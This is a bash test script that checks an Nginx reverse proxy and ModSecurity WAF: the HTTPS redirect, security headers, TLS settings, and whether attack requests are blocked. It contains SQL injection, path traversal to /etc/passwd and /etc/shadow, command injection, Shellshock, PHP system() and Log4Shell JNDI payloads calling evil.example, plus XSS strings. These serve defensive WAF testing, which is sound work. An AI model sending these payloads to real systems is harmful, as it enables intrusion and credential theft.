#!/usr/bin/env bash
# Nginx + WAF tester: checks the reverse proxy and the ModSecurity protection
# 
# Usage: ./nginx.sh [HTTPS_URL]
# 	default HTTPS_URL	https://localhost:8443
# 	env HTTP_URL		HTTP entry point, check the redirect of http://localhost:8080
# 	env CA_CERT			path to the certificate (otherwise use -k)
# 	env NGINX_CTR		nginx container name (nginx)
# 	env WAF_POST_PATH	path used for POST attacks (/)
# 	env API_PREFIX		API path prefix (/api)

set -uo pipefail

# --- Config ---
URL="${1:-https://localhost:8443}"
HTTP_URL="${HTTP_URL:-http://localhost:8080}"
NGINX_CTR="${NGINX_CTR:-nginx}"
WAF_POST_PATH="${WAF_POST_PATH:-/}"
API_PREFIX="${API_PREFIX:-/api}"

TIMEOUT=10 # 10 secs

PASS=0
FAIL=0
WARN=0
SKIP=0
WAF_TOTAL=0
WAF_BLOCKED=0
POST_OK=0
POST_REASON="not checked"
JSON_OK=0
JSON_REASON="not checked"

# --- TLS option ---
if [[ -n "${CA_CERT:-}" ]]; then
		TLS_OPTS=(--http1.1 --cacert "$CA_CERT")
else
		TLS_OPTS=(--http1.1 -k) # if certificate auto-signed
fi

# Color (used only in terminal)
if [[ -t 1 ]]; then # -t 1 check if 'stdout' is the true one and not redirect
		GREEN=$'\e[32m'
		RED=$'\e[31m'
		YELLOW=$'\e[33m'
		BOLD=$'\e[1m'
		RESET=$'\e[0m'
else
		GREEN=""
		RED=""
		YELLOW=""
		BOLD=""
		RESET=""
fi

# Temporary folder automatically removed at end of script
TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT #remove the folder and quit
BODY="$TMP_DIR/body"
HEADER="$TMP_DIR/header"

# --- Outputs ---
ok()			{ echo "${GREEN}[OK]${RESET}	$1"; PASS=$((PASS + 1)); }
ko()			{ echo "${RED}[FAIL]${RESET}	$1: $2"; FAIL=$((FAIL + 1)); }
warn()			{ echo "${YELLOW}[WARN]${RESET}	$1: $2";	WARN=$((WARN + 1)); }
skip()			{ echo "${YELLOW}[SKIP]${RESET}	$1: $2";	SKIP=$((SKIP + 1)); }
section()		{ echo; echo "${BOLD}=== $1 ===${RESET}"; }

# --- Requests ---

# http_code [curl options] URL: HTTP status code (000 if no response)
http_code() {
		curl "${TLS_OPTS[@]}" -s -o /dev/null -w "%{http_code}" --max-time "$TIMEOUT" "$@"
}
#	-w "%{http_code} isolate the http code from the response

# expect_code description | accepted code | received_code
expect_code() {
		local desc="$1" expec="$2" rec="$3"
		if [[ " $expec " == *" $rec"* ]]; then
				ok "$desc (code $rec)"
		else
				ko "$desc" "expected $expec, received $rec"
		fi
}

# expect_code_or_warn | description | expected code | received
# Due to http2 instead of http1.x, it's binary request so the size is bit different.
# Reject URI/head too high: no defined due to http2
# large_client_buffers. low trafic so acceptable behind the WAF
expect_code_or_warn() {
	local desc="$1" expec="$2" rec="$3"
	if [[ "$expec " == *" $rec"* ]]; then
			ok "$desc (code $rec)"
	else
			warn "$desc" "expected $expec, received $rec (option, not blocking)"
	fi
}

# expect_no_leak | description | regex of sensitive content | [curl options] URL
# Judge the Content of the response, not the status_code
expect_no_leak() {
		local desc="$1" pattern="$2" code
		shift 2 # shift delete arguments (shift 2 delete 1st and 2nd arguments)
		: > "$BODY" # empty or create a file | : is no operation but always works | equivalent to touch > "$BODY"
		code="$(curl "${TLS_OPTS[@]}" -s --path-as-is -o "$BODY" -w "%{http_code}" --max-time "$TIMEOUT" "$@")"
		
		if [[ "$code" == "000" ]]; then
				ko "$desc" "no response from the server"
		elif grep -qE "$pattern" "$BODY"; then
				ko "$desc" "sensitive content returned (code $code)!"
		else
				ok "$desc (code $code, no sensitive content returned)"
		fi
}

# waf_block |description| [curl options] URL: malicious request must be blocked (403 Forbidden)
waf_block() {
		local desc="$1" code
		shift
		WAF_TOTAL=$((WAF_TOTAL + 1))
		code="$(http_code "$@")"
		if [[ "$code" == "403" ]]; then
				WAF_BLOCKED=$((WAF_BLOCKED + 1))
				ok "$desc (blocked)"
		else
				ko "$desc" "not blocked (received $code as expected 403)"
		fi
}



waf_allow(){
	local desc="$1" code
	shift
	code="$(http_code "$@")"
	if [[ "$code" == "403" ]]; then
			ko "$desc" "false positive: fair request blocked (403)"
	elif [[ "$code" == "000" ]]; then
			ko "$desc" "no repsonse from the server"
	else
			ok "$desc (allowed, code $code)"
	fi
}

# Building vlaid JSON body with special chars and escaping quotes
json_body() {
		python3 -c 'import json, sys; print(json.dumps({"comment": sys.argv[1]}))' "$1"
}

# Attck vector | Same payload sent in different parts of the request
attack_query() { 
		waf_block "$1 [query attack]" -G --data-urlencode "q=$2" "$URL/";
}

attack_cookie() {
		waf_block "$1 [cookie attack]" --cookie "pref=$2" "$URL/"; 
}

attack_form() {
		if [[ $POST_OK -eq 1 ]]; then
				waf_block "$1 [form body]" --data-urlencode "comment=$2" "$URL$WAF_POST_PATH"
		else
				skip "$1 [form body]" "$POST_REASON"
		fi
}

attack_json() {
		if [[ $JSON_OK -eq 1 ]]; then
				waf_block "$1 [JSON body]" -H "Content-Type: application/json" --data-binary "$(json_body "$2")" "$URL$WAF_POST_PATH"
		else
				skip "$1 [JSON body]" "$JSON_REASON"
		fi
}

# Fair Counters
allow_query() {
		waf_allow "$1 [query allowed]" -G --data-urlencode "q=$2" "$URL/";
}
allow_form() {
		if [[ $POST_OK -eq 1 ]]; then
				waf_allow "$1 [form body]" --data-urlencode "comment=$2" "$URL$WAF_POST_PATH"
		else
				skip "$1 [form body]" "$POST_REASON"
		fi
}

allow_json() {
	if [[ $JSON_OK -eq 1 ]]; then
			waf_allow "$1 [JSON body]" -H "Content-Type: application/json" --data-binary "$(json_body "$2")" "$URL$WAF_POST_PATH"
	else
			skip "$1 [JSON body]" "$JSON_REASON"
	fi
}

echo "${BOLD} Nginx + WAF tests on $URL${RESET}"

# end of helpers
# Launching tests
#
section "1. HTTPS and TLS"

read -r code location <<< "$(curl -s -o /dev/null -w "%{http_code} %{redirect_url}" \
								--max-time "$TIMEOUT" "$HTTP_URL/")"

if [[ "$code" == "301" && "$location" == https://* ]]; then
		ok "HTTP redirects to HTTPS (code $code -> $location)"
else
		ko "HTTP redirects to HTTPS" "expected 301 to https://..., received ${code:-none} ${location:-}"
fi

# Response header from home page reused on next checks
: > "$HEADER"
curl "${TLS_OPTS[@]}" -s -o /dev/null -D "$HEADER" --max-time "$TIMEOUT" "$URL/"

#	Verif HSTS header presence
if grep -qi '^strict-transport-security:' "$HEADER"; then
		ok "HSTS header present"
else
		warn "HSTS header" "missing (browsers may still try plain HTTP first)"
fi

# 	Verif Nginx version
if grep -qiE '^server: *nginx/[0-9]' "$HEADER"; then
		warn "Server version hidden" "version disclosed: $(grep -i '^server:' "$HEADER" | tr -d '\r')"
else
		ok "Server version hidden"
fi

# Check dir Content-Type-Options
if grep -qiE '^x-content-type-options: *nosniff' "$HEADER"; then
		ok "X-Content-Type-Options: nosniff present"
else
		warn "X-Content-Type-Options" "missing (browsers may guess content types)"
fi

if grep -qiE '^x-frame-options:|^content-security-policy:.*frame-ancestors' "$HEADER"; then
		ok "Clickjacking protection header present"
else
		warn "Clickjacking protection" "no X-Frame-Options nor CSP frame-ancestors"
fi

if command -v podman >/dev/null 2>&1; then
		protocols="$(podman exec "$NGINX_CTR" nginx -T 2>/dev/null | grep -E '^\s*ssl_protocols' || true)"
		if [[ -z "$protocols" ]]; then
				ok "Obsolete TLS protocols disabled (TLSv1.2 TLSv1.3)"
		elif grep -qE 'SSLv|TLSv1(\.1)?[[:space:];]' <<< "$protocols"; then
				ko "Obsolete TLS protocols disabled" "$(echo "$protocols" | xargs)"
		else
				ok "Obsolete TLS protocols disabled ($(echo "$protocols" | xargs))"
		fi
else
		skip "Obsolete TLS protocols disabled" "podman not found (Script running outside the VM ? )"
fi

# End of HTTPS and TLS tests
# Begin NGINX tests
#

section "2. NGINX tests"

expect_code "Home page reachable" "200 302" "$(http_code "$URL/")"
expect_code "Static file served" "200 404" "$(http_code "$URL/static/admin/css/base.css")"

if command -v podman >/dev/null 2>&1; then
		if podman exec "$NGINX_CTR" nginx -t >/dev/null 2>&1; then
				ok "NGINX config syntax"
		else
				ko "NGINX config syntax" "nginx -t failed (run it manually for details)"
		fi
else
		skip "NGINX config syntax" "podman not found (Running outside the VM ? )"
fi

head -c 25M /dev/zero > "$TMP_DIR/big.bin"

expect_code "25MB upload rejected" "413" "$(http_code -X POST --data-binary "@$TMP_DIR/big.bin" "$URL/")"

expect_code "Fake Host header rejected" "400 403" "$(http_code -H "Host: pirate.com" "$URL/")"
expect_code "TRACE method rejected" "403 405 501" "$(http_code -X TRACE "$URL/")"
expect_code "Unknown method rejected" "400 403 405 501" "$(http_code -X FOOD "$URL/")"

# With a long element 10.000 chars
LONG="$(head -c 10000 /dev/zero | tr '\0' 'a')"

expect_code_or_warn "Over-long URI rejected" "400 414" "$(http_code "$URL/?q=$LONG")"
expect_code_or_warn "Over-large header rejected" "400 431 494" "$(http_code -H "X-Big: $LONG" "$URL/")"

# End of NGINX tests
# BEgin Sensitives and traversal path tests
#

section "3. Sensitives files and traversal path"

expect_no_leak "Traversal /static/../etc/passwd" 		"root:x:0:0" "$URL/static/../etc/passwd"
expect_no_leak "Off-by-slash /static../etc/passwd"		"root:x:0:0" "$URL/static../etc/passwd"
expect_no_leak "Off-by-slash on nginx config"			"proxy_pass|upstream" "$URL/static../etc/nginx/conf.d/default.conf"
expect_no_leak "/.env not exposed"					"DB_PASSWORD|SECRET_KEY" "$URL/.env"
expect_no_leak "/.git not exposed"					"repository|format|version" "$URL/.git/config"

read -r code ctype <<< "$(curl "${TLS_OPTS[@]}" -s -o /dev/null -w "%{http_code} %{content_type}" --max-time "$TIMEOUT" "$URL$API_PREFIX/this-route-does-not-exist")"

if [[ "$code" == "404" ]]; then
		ok "Unknown API route returns 404 (${ctype:-no content type})"
elif [[ "$code" == "200" && "${ctype:-}" == text/html* ]]; then
		ko "Unknown API route returns 404" "received 2000 text/html: the SPA fallback answers API routes"
else
		warn "Unknown API route returns 404" "received ${code:-none} ${ctype:-}"
fi

# End Sensitives and tracersal path tests
# Begin WAF tests
# Start with easy refused
#

section "4. WAF baseline"

waf_allow "Benign query string" -G --data-urlencode "q=hello" "$URL/"

code="$(http_code --data-urlencode "comment=hello" "$URL$WAF_POST_PATH")"
if [[ "$code" == "403" || "$code" == "000" ]]; then
		POST_REASON="a benign POST on $WAF_POST_PATH already gets $code (set WAF_POST_PATH)"
		skip "Benign form POST" "$POST_REASON"
else
		POST_OK=1
		ok "Benign form POST (code $code)"
fi

if ! command -v python3 >/dev/null 2>&1; then
		JSON_REASON="python3 not found"
		skip "Benign JSON POST" "$JSON_REASON"
else
		code="$(http_code -H "Content-Type: application/json" --data-binary '{"comment":"hello"}' "$URL$WAF_POST_PATH")"
		if [[ "$code" == "403" || "$code" == "000" ]]; then
				JSON_REASON="a benign JSON POST on $WAF_POST_PATH already gets $code (set WAF_POST_PATH)"
				skip "Benign JSON POST" "$JSON_REASON"
		else
				JSON_OK=1
				ok "Benign JSON POST (code $code)"
		fi
fi

# End Easy WAF tests
# Start WAF Attacks: that must be blocked
#

section "5. WAF: attacks that must be blocked"

# SQL injection
attack_query	"SQLi: tautology"				"1' OR '1'='1"
attack_query	"SQLi: UNION SELECT"			"1 UNION SELECT username, password FROM auth_user"
attack_query	"SQLi: stacked query"			"1; DROP TABLE auth_user--"
attack_query	"SQLi: auth bypass"				"admin' OR 1=1--"
attack_query	"SQLi: time-based blind"		"1 AND SLEEP(5)"
attack_form		"SQLi: tautology"				"1' OR '1'='1"
attack_json		"SQLi: tautology"				"1' OR '1'='1"
attack_cookie	"SQLi: tautology"				"1' OR '1'='1"
waf_block		"SQLi: In referer [header]" -e 	"https://example/com/?id=1' UNION SELECT 1,2--" "$URL/"

# Traversal Path and file inclusion
attack_query	"Traversal: ../ sequence"		"../../../../etc/passwd"
waf_block		"Traversal: URL-encoded [raw]"	"$URL/?file=..%2f..%2f..%2fetc%2fpasswd"
attack_query	"LFI: sensitive system file"	"/etc/shadow"
waf_block		"Null byte injection [raw]"		"$URL/?file=avatar.png%00.php"
attack_query	"RFI: remote file by IP"		"http://10.0.0.1/shell.txt"

# Command Injection
attack_query	"RCE: command chaining"			"; cat /etc/passwd"
attack_query	"RCE: command subsitution"		'$(whoami)'
attack_query	"RCE: backticks"				'`id`'
attack_form		"RCE: command chaining"			"; cat /etc/passwd"
waf_block		"RCE: Shellshock [User-Agent]" -A '() { :; }; /bin/cat /etc/passwd' "$URL/"

# Code injection
attack_query	"PHP code injection" '<?php system($_GET["c"]); ?>'
attack_query	"Log4Shell	(JNDI)"	 '${jndi:ldap://evil.example/a}'
waf_block		"Log4Shell [header]" -H 'X-Api-Version: ${jndi:ldap://evil.example/a}' "$URL/"

# Security scanners
waf_block		"Scanner: Nikto [User-Agent]"	-A	"Mozilla/5.00 (Nikto/2.1.6)" "$URL/"
waf_block		"Scanner: sqlmap [User-Agent]"	-A 	"sqlmap/1.8 (https://sqlmap.org)" "$URL/"
waf_block		"Scanner: Nmap [User-Agent]"	-A 	"Mozilla/5.0 (compatible; Nmap Scripting Engine)" "$URL/"

# Cross-Site scripting
attack_query	"XSS: script tag"			"<script>alert(1)</script>"
attack_query	"XSS: event handler"		"<img src=x onerror=alert(1)>"
attack_query	"XSS: SVG onload"			"<svg onload=alert(1)>"
attack_query	"XSS: javascript: URI"		"javascript:alert(document.cookie)"
attack_form		"XSS: script tag"			"<script>alert(1)</script>"
attack_json		"XSS: event handler"		"<img src=x onerror=alert(1)"

# End of WAF attacks
# Begin of Waf : Legitimate request that shouldn't be bloqued
#
section "6. WAF: Legitimate requests"

allow_query "Accent and special chars"		"étéen hiver"
allow_query "Quotes and ampersand"			'say "hello" & we won'
allow_query "Emoji"							"🔥🔥🔥🔥🔥🔥"
allow_query "Chat sentence with SQL words"	"Select the best player from the leaderboard. Or drop me a message"

allow_form 	"Irish name "					"O'Connor"
allow_form 	"Email address"					"Jean.Dupont+test@example.local.com"
allow_json 	"Normal chat message"			"Oy ! Wanna play ?"
waf_allow	"Regular Browser [User-Agent]" -A "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.35 (KHTML, like Gecko) Chrome/131.0 Safari/537.36" "$URL/"

# End of Legitimate WAF
# SUMMARY
#

section "Summary"

echo "$PASS passed, $FAIL failed, $WARN warnings, $SKIP skipped"
echo "WAF: $WAF_BLOCKED/$WAF_TOTAL attacks blocked"

if [[ $WAF_TOTAL -gt 0 && $WAF_BLOCKED -eq 0 ]]; then
		echo
		echo "${YELLOW}Hint:${RESET} no attack was blocked. ModSecurity is probably off or in"
		echo "		DetectionONLY mode (it logs attacks but lets them through)."
elif [[ $WAF_BLOCKED -lt $WAF_TOTAL ]]; then
		echo
		echo "${YELLOW}Hint:${RESET} to see which rules fired, check the nginx logs:"
		echo "		podman logs $NGINX_CTR 2>&1 | grep -o 'id \"[0-9]*\"' | sort | uniq -c"
fi

if [[ $FAIL -eq 0 ]]; then
		exit 0
else
		exit 1
fi
